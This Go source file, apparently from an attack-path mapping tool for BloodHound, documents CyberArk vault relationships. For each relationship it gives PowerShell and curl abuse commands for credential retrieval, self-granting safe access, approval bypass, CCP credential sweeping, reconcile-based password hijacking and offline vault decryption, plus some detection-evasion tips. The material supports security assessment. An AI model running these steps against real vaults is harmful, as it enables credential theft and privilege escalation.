// Package graph provides data structures and functions for building
// BloodHound OpenGraph representations from CyberArk PVWA data.
package graph

// EdgeInfo holds security-relevant documentation for a BloodHound edge type,
// modeled after official SharpHound/AzureHound edge metadata.
type EdgeInfo struct {
	Description  string   `json:"description"`
	WindowsAbuse string   `json:"windowsAbuse"`
	LinuxAbuse   string   `json:"linuxAbuse"`
	OpsecNotes   string   `json:"opsecNotes"`
	References   []string `json:"references"`
}

// EdgeInfoMap contains security documentation for all CyberArkHound edge types.
var EdgeInfoMap = map[string]EdgeInfo{
	"CyberArk_HasAccessTo": {
		Description: "The source principal is a member of the safe containing the target account with one or more account access permissions (useAccounts and/or retrieveAccounts). This is the primary credential access edge in CyberArk. " +
			"The edge properties provide critical context: requiresApproval indicates whether dual-control enforcement is active (access requires an approval workflow before credentials can be retrieved); " +
			"bypassesApproval, present only when true, marks a member who skips that approval through accessWithoutConfirmation; " +
			"requiresSessionMonitoring and recordsSessionActivity indicate whether privileged sessions must be routed through PSM and whether session content is recorded. Expired safe memberships create no edge.",
		WindowsAbuse: "To retrieve the account password directly (requires retrieveAccounts permission):\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"$body = @{reason = 'authorized access'} | ConvertTo-Json\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" `\n" +
			"    -Method POST -Headers $headers -Body $body -ContentType 'application/json'\n\n" +
			"To connect to the target system via PSM without seeing the password (requires useAccounts permission):\n\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/PSMConnect\" `\n" +
			"    -Method POST -Headers $headers -Body $body -ContentType 'application/json'\n\n" +
			"If requiresApproval is true, first create an access request:\n\n" +
			"$reqBody = @{AccountId = '<accountId>'; Reason = 'authorized access'; AccessType = 'ImmediateAccess'} | ConvertTo-Json\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/MyRequests\" `\n" +
			"    -Method POST -Headers $headers -Body $reqBody -ContentType 'application/json'",
		LinuxAbuse: "To retrieve the account password directly (requires retrieveAccounts permission):\n\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"reason\":\"authorized access\"}'\n\n" +
			"To initiate a PSM session (requires useAccounts permission):\n\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/PSMConnect\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"reason\":\"authorized access\",\"ConnectionComponent\":\"PSM-SSH\"}'",
		OpsecNotes: "Every password retrieval and PSM session initiation is logged in the CyberArk Vault audit trail under the accessing user's identity. " +
			"If requiresApproval is true on the edge, submitting an access request creates a visible approval workflow entry that approvers and auditors can see — access without approval will be denied by the Vault. " +
			"If requiresSessionMonitoring or recordsSessionActivity is true, the session is fully isolated inside PSM: the user never receives the plaintext credential, " +
			"and keystrokes, screen captures, and commands may be recorded and stored in the session recording vault.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/getaccountpasswordvalue.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/dualcontrolworkflow.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/manage-psm-for-windows.htm",
		},
	},
	"CyberArk_CanGrantAccessTo": {
		Description: "The source principal has manageSafe or manageSafeMembers permission on the target safe. " +
			"This is a privilege escalation edge: the principal can add new safe members, modify existing member permissions, or remove members. " +
			"By adding themselves (or a controlled account) to the safe with retrieveAccounts permission, the attacker gains access to all accounts stored in that safe. Expired safe memberships create no edge.",
		WindowsAbuse: "Add yourself (or a controlled user) to the safe with full account access permissions:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"$body = @{\n" +
			"    MemberName  = '<attacker-user>'\n" +
			"    SearchIn    = 'Vault'\n" +
			"    Permissions = @{\n" +
			"        UseAccounts            = $true\n" +
			"        RetrieveAccounts       = $true\n" +
			"        ListAccounts           = $true\n" +
			"        ViewAuditLog           = $false\n" +
			"        ViewSafeMembers        = $false\n" +
			"    }\n" +
			"} | ConvertTo-Json -Depth 5\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes/<safeUrlId>/Members\" `\n" +
			"    -Method POST -Headers $headers -Body $body -ContentType 'application/json'\n\n" +
			"To modify an existing member's permissions instead:\n\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes/<safeUrlId>/Members/<memberName>\" `\n" +
			"    -Method PUT -Headers $headers -Body $body -ContentType 'application/json'",
		LinuxAbuse: "Add a controlled user to the safe with account retrieval permissions:\n\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Safes/<safeUrlId>/Members\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\n" +
			"    \"MemberName\": \"<attacker-user>\",\n" +
			"    \"SearchIn\": \"Vault\",\n" +
			"    \"Permissions\": {\n" +
			"      \"UseAccounts\": true,\n" +
			"      \"RetrieveAccounts\": true,\n" +
			"      \"ListAccounts\": true\n" +
			"    }\n" +
			"  }'",
		OpsecNotes: "All safe member additions and permission modifications are logged in the CyberArk Vault audit trail. " +
			"The new membership will immediately appear in PVWA's safe management UI and in periodic access reviews. " +
			"If SIEM integration is configured, safe membership changes may trigger real-time security alerts. " +
			"Consider using an existing compromised user that already appears in safe membership rather than adding a new member.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/safe-members-add.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/dv-managing-safes.htm",
		},
	},
	"CyberArk_CanApprove": {
		Description: "The source principal has dual-control approval authority over access requests for accounts within the target safe. " +
			"The approvalLevel property specifies the tier: 1 for first-level approval, 2 for second-level approval. " +
			"A principal with accessWithoutConfirmation permission bypasses the dual-control workflow entirely. " +
			"This edge enables dual-control bypass attacks: if the same principal also has CyberArk_HasAccessTo on an account in this safe where requiresApproval=true, " +
			"they can approve their own access requests. Two colluding principals can mutually authorize each other's requests. Expired safe memberships create no edge.",
		WindowsAbuse: "List pending incoming access requests (as approver):\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"$requests = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/IncomingRequests\" -Headers $headers\n" +
			"$requests.IncomingRequests | Select-Object RequestId, AccountDetails, Requester\n\n" +
			"Approve a specific request:\n\n" +
			"$confirmBody = @{Reason = 'Approved'} | ConvertTo-Json\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/IncomingRequests/<requestId>/Confirm\" `\n" +
			"    -Method POST -Headers $headers -Body $confirmBody -ContentType 'application/json'\n\n" +
			"For accessWithoutConfirmation: no approval step is required — retrieve the credential directly.",
		LinuxAbuse: "List pending incoming access requests:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/IncomingRequests\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"\n\n" +
			"Approve a request:\n\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/IncomingRequests/<requestId>/Confirm\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" \\\n" +
			"  -H \"Content-Type: application/json\" \\\n" +
			"  -d '{\"Reason\":\"Approved\"}'",
		OpsecNotes: "All approval actions are recorded in the CyberArk audit trail under the approving user's identity. " +
			"Self-approval — where the same account submits and approves its own request — may be flagged by security monitoring rules or periodic audit reviews. " +
			"Mutual approval between two colluding accounts is harder to detect without correlated analysis across request and approval events. " +
			"Look for accounts that appear in both CyberArk_HasAccessTo (with requiresApproval=true) and CyberArk_CanApprove edges on the same safe.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/approve-request.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/dualcontrolworkflow.htm",
		},
	},
	"CyberArk_CanBackup": {
		Description: "The source principal can back up the target safe: it holds the backupSafe safe-member permission (source=safeMember), or the user holds the Backup All Safes vault authorization (source=vaultAuthorization, one edge to every collected safe). " +
			"A backup, made with the PAReplicate utility or by Disaster Recovery replication, copies the safe's files out of the Vault to a machine the backup user runs it from. The copy is still encrypted: each item's key is wrapped by the safe key and, separately, by the Vault's recovery public key. " +
			"Synacktiv's cyberark-vault-dissector showed that whoever also holds the Vault's key material can decrypt such a copy offline: the recovery private key (recprv.key) alone, or the server key (server.key) together with the Vault database or the Backup.key. That decryption bypasses safe permissions, dual control and the Vault audit trail. " +
			"Because the key material is not in the graph, this edge does not by itself give its target. Built-in members such as the Backup Users and DR Users groups are expected here; review who belongs to them and where the key files live. " +
			"CyberArk sources differ on whether PAReplicate needs both the authorization and the per-safe permission, so an edge is drawn for either; principals with both (two edges with different sources) are the clearest candidates. Expired safe memberships create no edge.",
		WindowsAbuse: "Backups use the PAReplicate utility from the Vault Backup Utility package, run on a machine that can reach the Vault (TCP 1858). With a credential file for the backup user:\n\n" +
			"CreateCredFile.exe user.ini Password /Username <backupUser> /Password <password>\n" +
			"PAReplicate.exe Vault.ini /LogonFromFile user.ini /FullBackup\n\n" +
			"The replicated safe files remain encrypted. Decrypting them offline needs the Vault's key material, for example with Synacktiv's tool (authorized testing only):\n\n" +
			"arkdissector -r recprv.key -id <replicated Safes\\Data\\<safe> folder>",
		LinuxAbuse: "PAReplicate is a Windows utility; run the replication from a Windows host. Decrypting a copied safe offline works from Linux with Synacktiv's cyberark-vault-dissector (authorized testing only):\n\n" +
			"pipx install git+https://github.com/synacktiv/cyberark-vault-dissector\n" +
			"arkdissector -r recprv.key -id Safes/Data/<safe>/Root\n" +
			"arkdissector -s server.key --ibd vault_safes.ibd -i \"Safes/Data/<safe>/Root/<item>\"",
		OpsecNotes: "Replication logs on to the Vault as the backup user and is recorded in the Vault audit trail; backups normally run on a fixed schedule from a known backup server, so a replication from a new host or at an unusual time stands out. " +
			"Decrypting a copy offline leaves no trace in the Vault at all, which is why the copies and the key files (recprv.key, server.key, Backup.key, and the .pass/.ini credential files on component and backup servers) must be protected like the Vault itself.",
		References: []string{
			"https://github.com/synacktiv/cyberark-vault-dissector",
			"https://live.paloaltonetworks.com/t5/pam-self-hosted-articles/pareplicate-configuration-and-usage/ta-p/1429571",
			"https://live.paloaltonetworks.com/t5/pam-self-hosted-articles/built-in-users-and-groups/ta-p/1427665",
		},
	},
	"CyberArk_CanRetrieveViaCCP": {
		Description: "The source CyberArk Application (AppID) is a member of the safe containing the target account with useAccounts and/or retrieveAccounts permission, " +
			"and can therefore retrieve that account's credential through the Central Credential Provider (CCP / AIMWebService) REST API — typically with a single GET request and without any interactive PVWA login. " +
			"The edge properties carry the application's authentication posture: appIsUnrestricted=true means the AppID has no Allowed Machines and no OS user / path / hash / certificate binding, " +
			"so knowledge of the AppID alone is enough to pull the credential from anywhere that can reach the CCP endpoint; if the application's restrictions could not be read, appIsUnrestricted is false and the application is marked authenticationsUnknown. allowedMachines lists the IPs/hosts permitted to use the AppID (if any), " +
			"and isDefaultCCPApp=true flags the out-of-the-box AIMWebService application, which usually has access to every safe. " +
			"Tradecraft credit: Marat Nigmatullin (@_mnigma_, FalconForce) — \"4 GET requests = 3 Domain admins: CyberArk magic you didn't know about\", SO-CON 2026.",
		WindowsAbuse: "Retrieve the credential directly from the CCP endpoint using the application's AppID. No PVWA token is required — only network access to the CCP server " +
			"(and, if appIsUnrestricted=false, the request must originate from one of the allowedMachines / run as the permitted OS user / binary):\n\n" +
			"$ccp = 'https://<CCP_Server>'\n" +
			"# Exact lookup for a single account (CCP returns at most ONE match per request):\n" +
			"Invoke-RestMethod -Uri \"$ccp/AIMWebService/api/Accounts?AppID=<AppID>&Safe=<safeName>&UserName=<userName>&Address=<address>\"\n\n" +
			"# RegExp query to search/enumerate the vault one match at a time (QueryFormat=regexp):\n" +
			"Invoke-RestMethod -Uri \"$ccp/AIMWebService/api/Accounts?AppID=<AppID>&QueryFormat=regexp&Query=username=adm\"\n" +
			"Invoke-RestMethod -Uri \"$ccp/AIMWebService/api/Accounts?AppID=<AppID>&QueryFormat=regexp&Query=username=admin;Address=domain1.local\"\n\n" +
			"# The default CCP application usually has access to ALL safes:\n" +
			"Invoke-RestMethod -Uri \"$ccp/AIMWebService/api/Accounts?AppID=AIMWebService&QueryFormat=regexp&Query=username=domainadmin;Address=domain1.local\"\n\n" +
			"The JSON response includes the plaintext 'Content' field (the password) plus account metadata.",
		LinuxAbuse: "Pull the credential from the CCP REST API with curl (the response 'Content' field is the plaintext password):\n\n" +
			"CCP='https://<CCP_Server>'\n" +
			"# Exact, single-account retrieval:\n" +
			"curl -s \"$CCP/AIMWebService/api/Accounts?AppID=<AppID>&Safe=<safeName>&UserName=<userName>&Address=<address>\"\n\n" +
			"# RegExp enumeration (one match per request — iterate to sweep the vault):\n" +
			"curl -s \"$CCP/AIMWebService/api/Accounts?AppID=<AppID>&QueryFormat=regexp&Query=username=adm\"\n" +
			"curl -s \"$CCP/AIMWebService/api/Accounts?AppID=<AppID>&QueryFormat=regexp&Query=username=som[a-z]username[0-9];Address=hostname[a-z].local\"\n\n" +
			"# Default AIMWebService AppID — most likely reads every safe:\n" +
			"curl -s \"$CCP/AIMWebService/api/Accounts?AppID=AIMWebService&QueryFormat=regexp&Query=username=admin;Address=domain1.local\"\n\n" +
			"# If a client certificate is required, supply it:\n" +
			"curl -s --cert client.pem --key client.key \"$CCP/AIMWebService/api/Accounts?AppID=<AppID>&Query=Safe=<safeName>;UserName=<userName>\"",
		OpsecNotes: "CCP credential requests are served outside the interactive PVWA workflow and are not subject to dual-control approval, so a successful retrieval will not raise an approval request. " +
			"CCP usage is still recorded (the Provider writes to its local logs and CCP activity can be collected centrally), and credential retrievals appear in the Vault audit trail under the application identity. " +
			"Because each request returns at most one match, RegExp vault sweeps generate a high volume of requests. " +
			"Detection (per Nigmatullin, SO-CON 2026) keys on CCP responses such as \"Too many password objects\" or \"The Credential Provider has encountered an error\", which indicate brute-force / over-broad RegExp queries. " +
			"Prefer Exact queries against known Safe/Object/UserName values to stay quiet; sweeping RegExp queries are noisy. " +
			"CI/CD runners (GitLab, Azure DevOps, Bitbucket) that hold an AppID are a common foothold for reaching the CCP endpoint.",
		References: []string{
			"https://docs.cyberark.com/credential-providers/latest/en/content/ccp/calling-the-web-service-using-rest.htm",
			"https://docs.cyberark.com/credential-providers/latest/en/content/ccp/the-central%20-credential-provider.htm",
			"https://docs.cyberark.com/credential-providers/latest/en/content/ccp/api-ccp-usage.htm",
			"https://github.com/SpecterOps/presentations/tree/main/SO-CON%202026",
		},
	},
	"CyberArk_CCPAllowedFrom": {
		Description: "The target Active Directory computer appears in the source CyberArk Application's Allowed Machines list — it is one of the hosts permitted to present this AppID to the Central Credential Provider (CCP / AIMWebService) endpoint. " +
			"This is inferred by matching the Allowed Machines value to a computer name; IP-only entries (targetIsIP=true) will not resolve to a Computer node. " +
			"When machineIsOnlyRestriction=true, the Allowed Machines binding is the AppID's ONLY authentication factor (no OS user / path / hash / certificate), so control of this host is sufficient to wield the AppID and retrieve every credential it can read via CCP. " +
			"Tradecraft credit: Marat Nigmatullin (@_mnigma_, FalconForce) — \"4 GET requests = 3 Domain admins: CyberArk magic you didn't know about\", SO-CON 2026.",
		WindowsAbuse: "From the allowed host, request the credential through the CCP endpoint — the request now originates from a permitted machine, satisfying the Allowed Machines restriction:\n\n" +
			"$ccp = 'https://<CCP_Server>'\n" +
			"Invoke-RestMethod -Uri \"$ccp/AIMWebService/api/Accounts?AppID=<AppID>&Safe=<safeName>&UserName=<userName>&Address=<address>\"\n\n" +
			"# Then follow the application's CyberArk_CanRetrieveViaCCP edges to see exactly which accounts become reachable from here.",
		LinuxAbuse: "From the allowed host, pull the credential via CCP (the response 'Content' field is the plaintext password):\n\n" +
			"curl -s \"https://<CCP_Server>/AIMWebService/api/Accounts?AppID=<AppID>&Safe=<safeName>&UserName=<userName>&Address=<address>\"\n\n" +
			"# If a client certificate is also required (machineIsOnlyRestriction=false), supply it with --cert/--key.",
		OpsecNotes: "Issuing the request from an approved host is exactly the intended use of the AppID, so it blends in with legitimate CCP traffic. " +
			"Retrievals are still recorded under the application identity and CCP usage can be collected centrally. " +
			"If machineIsOnlyRestriction is false, the Allowed Machines check is only one of several factors and landing on this host alone will not yield credentials.",
		References: []string{
			"https://docs.cyberark.com/credential-providers/latest/en/content/ccp/calling-the-web-service-using-rest.htm",
			"https://docs.cyberark.com/credential-providers/latest/en/content/cp%20and%20ascp/application-details.htm",
		},
	},
	"CyberArk_CanHijackViaReconcile": {
		Description: "The source principal holds account-management permission (addAccounts and/or manageSafe) on the safe named in viaSafe, and that safe contains accounts whose platform defines the target account as its privileged reconcile account. " +
			"By creating a new account (or redirecting an existing one) on that platform and pointing it at a chosen target system/identity, the principal causes the CPM to use the reconcile account to reset the target's password to a value stored in the Vault — which the principal can then retrieve. " +
			"The reconcile account is typically a highly privileged credential (e.g. a domain admin), so this is a privilege-escalation edge: its blast radius is whatever the reconcile account is authorized to reset (follow the reconcile account's own CyberArk_SyncsToADUser / CyberArk_CanConnect edges). " +
			"Tradecraft credit: Marat Nigmatullin (@_mnigma_, FalconForce) — \"4 GET requests = 3 Domain admins: CyberArk magic you didn't know about\", SO-CON 2026.",
		WindowsAbuse: "On a platform that uses the target reconcile account, create an account that points at the victim, then drive CPM reconciliation so the reconcile credential resets the victim's password:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# 1. Add an account on the reconcile-enabled platform, addressed at the target:\n" +
			"$body = @{\n" +
			"    safeName   = '<viaSafe>'\n" +
			"    platformId = '<reconcileEnabledPlatform>'\n" +
			"    userName   = '<target-account>'\n" +
			"    address    = '<target-host-or-domain>'\n" +
			"    secretType = 'password'\n" +
			"} | ConvertTo-Json\n" +
			"$acct = Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts\" -Method POST -Headers $headers -Body $body -ContentType 'application/json'\n\n" +
			"# 2. Trigger reconciliation (the CPM uses the privileged reconcile account to reset the target):\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/$($acct.id)/Reconcile\" -Method POST -Headers $headers\n\n" +
			"# 3. Retrieve the now-known target password:\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/$($acct.id)/Password/Retrieve\" -Method POST -Headers $headers -Body '{}' -ContentType 'application/json'",
		LinuxAbuse: "Same primitive with curl — add an account on the reconcile-enabled platform addressed at the victim, reconcile, then retrieve:\n\n" +
			"# 1. Create the account\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts\" -H \"Authorization: Bearer $TOKEN\" -H 'Content-Type: application/json' \\\n" +
			"  -d '{\"safeName\":\"<viaSafe>\",\"platformId\":\"<reconcileEnabledPlatform>\",\"userName\":\"<target-account>\",\"address\":\"<target-host-or-domain>\",\"secretType\":\"password\"}'\n\n" +
			"# 2. Reconcile (uses the privileged reconcile account)\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Reconcile\" -H \"Authorization: Bearer $TOKEN\"\n\n" +
			"# 3. Retrieve the reset target password\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Password/Retrieve\" -H \"Authorization: Bearer $TOKEN\" -H 'Content-Type: application/json' -d '{}'",
		OpsecNotes: "This is destructive: it RESETS the target account's password, which will break any legitimate use of that account and is highly visible in the target system's logs (e.g. Windows 4724/4738 password-reset events) and in the CyberArk audit trail. " +
			"Account creation, the reconcile operation, and the password retrieval are all logged under the acting user. Use only in a lab or with explicit change-controlled authorization. " +
			"The reconcile account is normally used only by the CPM — human-initiated reconciliation against an unexpected target is a strong detection opportunity.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/defining-reconcile-account.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/rest-api-reconcile-account.htm",
			"https://github.com/SpecterOps/presentations/tree/main/SO-CON%202026",
		},
	},
	"CyberArk_MemberOf": {
		Description: "The source CyberArk user or group is a member of the target CyberArk group. " +
			"Group membership is cumulative: a user inherits all permissions granted to every group they belong to across all safes. " +
			"Group edges to safes flow transitively through this membership edge, enabling credential access without direct safe membership. " +
			"The edge comes from each user's group memberships (source=userDetails) and from each group's member list (source=groupMembers); a membership reported by both yields one edge.",
		WindowsAbuse: "Group membership itself does not directly grant credential access — follow the group's outgoing edges (CyberArk_HasAccessTo, CyberArk_CanGrantAccessTo) " +
			"to identify which accounts and safes are reachable. Enumerate effective group safe memberships:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# List all safes where this group is a member\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes?search=<safeName>\" -Headers $headers\n" +
			"# Check group membership in a specific safe\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes/<safeUrlId>/Members\" -Headers $headers",
		LinuxAbuse: "Enumerate safes where the group has membership:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Safes/<safeUrlId>/Members\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"",
		OpsecNotes: "Group membership queries via the REST API are generally not audited in the CyberArk Vault audit trail. " +
			"Effective permission chains through group membership may not be immediately visible in standard PVWA safe membership reports, " +
			"which can list the group rather than its individual members.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/managing-vault-groups.htm",
		},
	},

	"CyberArk_Contains": {
		Description: "The source CyberArk safe contains the target account. " +
			"This is a structural containment relationship: all safe members with account access permissions (useAccounts or retrieveAccounts) can interact with accounts linked through this edge. " +
			"Used for graph traversal — CyberArk_HasAccessTo on the safe's parent combined with this edge maps out full credential exposure.",
		WindowsAbuse: "This edge is used for attack path traversal rather than direct exploitation. " +
			"Enumerate all accounts within a safe to discover reachable credentials:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts?safeName=<safeName>\" -Headers $headers",
		LinuxAbuse: "Enumerate accounts within a safe:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Accounts?safeName=<safeName>\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"",
		OpsecNotes: "This structural relationship does not generate audit events on its own. " +
			"Account enumeration within a safe requires the ListAccounts permission and is logged in the Vault audit trail.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/accounts.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/dv-managing-safes.htm",
		},
	},

	"CyberArk_Created": {
		Description: "The source CyberArk user created the target safe. " +
			"Safe creators are recorded in safe metadata and may retain implicit administrative access depending on vault configuration. " +
			"In some CyberArk deployments, the creator is automatically added as a safe member with elevated permissions at creation time.",
		WindowsAbuse: "Verify whether the creator still has active membership in the safe and what permissions they hold:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Safes/<safeUrlId>/Members\" -Headers $headers | " +
			"Select-Object -ExpandProperty Members | Where-Object {$_.MemberName -eq '<creatorName>'}",
		LinuxAbuse: "Check if the creator still has safe membership:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Safes/<safeUrlId>/Members\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\" | jq '.Members[] | select(.MemberName==\"<creatorName>\")'",
		OpsecNotes: "Safe creation is logged in the Vault audit trail. The creator's identity is preserved in the safe's metadata properties. " +
			"This relationship is informational — actual access capability requires the creator to have an active safe membership.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/sdk/safes-create.htm",
		},
	},
	"CyberArk_ManagedBy": {
		Description: "The target safe is managed by the source CyberArk CPM (Central Password Manager) user. " +
			"The CPM service account has privileged programmatic access to all accounts in managed safes: it performs automated password rotation, verification, and reconciliation. " +
			"Compromising the CPM service account or the CPM server itself grants implicit access to all managed credentials and the ability to disrupt password management operations.",
		WindowsAbuse: "The CPM service account credentials are stored in a dedicated CPM safe within the CyberArk Vault. " +
			"Compromise of the CPM server (typically a Windows Server running CyberArk Password Manager service) may expose credentials through memory or configuration files:\n\n" +
			"# On the CPM server, the service uses the Vault SDK — look for CyberArk process memory or config files\n" +
			"# CPM communicates with the Vault on port 1858 (Vault protocol)\n" +
			"# Configuration: C:\\Program Files (x86)\\CyberArk\\Password Manager\\Vault\\Vault.ini\n" +
			"# Trigger unauthorized password rotation (disruption):\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Change\" `\n" +
			"    -Method POST -Headers $headers",
		LinuxAbuse: "CPM is primarily a Windows component. However, UNIX CPM (for managing Unix/Linux accounts) may run on Linux:\n\n" +
			"# Check CPM configuration on Linux deployments\n" +
			"ls /opt/CARKcpm/\n" +
			"cat /opt/CARKcpm/vault/vault.ini\n\n" +
			"# Trigger password rotation via REST API:\n" +
			"curl -s -X POST \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Change\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"",
		OpsecNotes: "CPM service account activity is logged under the CPM user identity in the Vault audit trail. " +
			"Unexpected password rotations or verification failures generate alerts and may be visible in PVWA's account activity view. " +
			"CPM users are among the most privileged accounts in a CyberArk deployment — their compromise is a critical security event that typically triggers incident response.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/managing-the-cpm.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pas-installation/install-cpm.htm",
		},
	},

	"CyberArk_UsesPlatform": {
		Description: "The source account is configured to use the target platform definition. " +
			"The platform governs: password policy (complexity, rotation frequency), connection settings, dual-control requirements, PSM server routing, and Master Policy exception flags. " +
			"All accounts sharing a platform share the same security policy baseline — a platform-level policy exception affects every account on that platform simultaneously.",
		WindowsAbuse: "Retrieve platform configuration to identify policy exceptions that weaken security controls:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Get platform details including policy exceptions\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Platforms/<platformId>\" -Headers $headers\n\n" +
			"# Look for: RequireDualControlPasswordAccessApproval=false (disables dual control)\n" +
			"# Look for: EnforceCheckinCheckoutExclusiveAccess=false (allows concurrent access)\n" +
			"# List all accounts on this platform to identify the scope of affected accounts:\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts?platformId=<platformId>\" -Headers $headers",
		LinuxAbuse: "Retrieve platform configuration:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Platforms/<platformId>\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"\n\n" +
			"List accounts using this platform:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Accounts?platformId=<platformId>\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"",
		OpsecNotes: "Platform configuration reads are non-invasive and generally not audited. " +
			"Platform modifications require Vault Administrator or equivalent privileges and are logged. " +
			"Unexpected platform reassignment of high-value accounts may indicate privilege escalation attempts.",
		References: []string{
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/manage-platforms.htm",
			"https://docs.cyberark.com/pam-self-hosted/latest/en/content/pasimp/master-policy.htm",
		},
	},
	"CyberArk_UsedAccount": {
		Description: "The source CyberArk user has historically accessed the target account, as recorded in CyberArk audit logs. " +
			"Unlike CyberArk_HasAccessTo (which shows current permissions), this edge confirms actual historical credential use. " +
			"The lastUsedTime property indicates the most recent access timestamp, lastActivity indicates the action type (e.g. RetrievePassword, Connect), " +
			"and usageCount shows the total number of recorded activities within the collection window. " +
			"retrieveCount, connectCount and cpmCount split that total into password retrievals, sessions and CPM operations; " +
			"credentialAccess is true when a person retrieved the password or connected at least once, and false for CPM housekeeping.",
		WindowsAbuse: "This edge is primarily forensic and investigative rather than directly exploitable. " +
			"Use it to identify which accounts are operationally active, which users have the broadest credential access history, " +
			"and which credentials are most likely to be cached or in active use by target users:\n\n" +
			"$pvwaURL = 'https://<pvwa>'\n" +
			"$headers = @{Authorization = \"Bearer $token\"}\n" +
			"# Query account activity history directly\n" +
			"Invoke-RestMethod -Uri \"$pvwaURL/PasswordVault/API/Accounts/<accountId>/Activities\" -Headers $headers",
		LinuxAbuse: "Query account activity history:\n\n" +
			"curl -s \"https://<pvwa>/PasswordVault/API/Accounts/<accountId>/Activities\" \\\n" +
			"  -H \"Authorization: Bearer $TOKEN\"",
		OpsecNotes: "This edge is derived from existing audit log data — the historical access events are already recorded. " +
			"Querying this data does not generate new audit events. " +
			"Note that a user may have accessed an account historically but no longer have current permissions — always cross-reference with CyberArk_HasAccessTo edges to confirm active access rights.",
		References: []string{
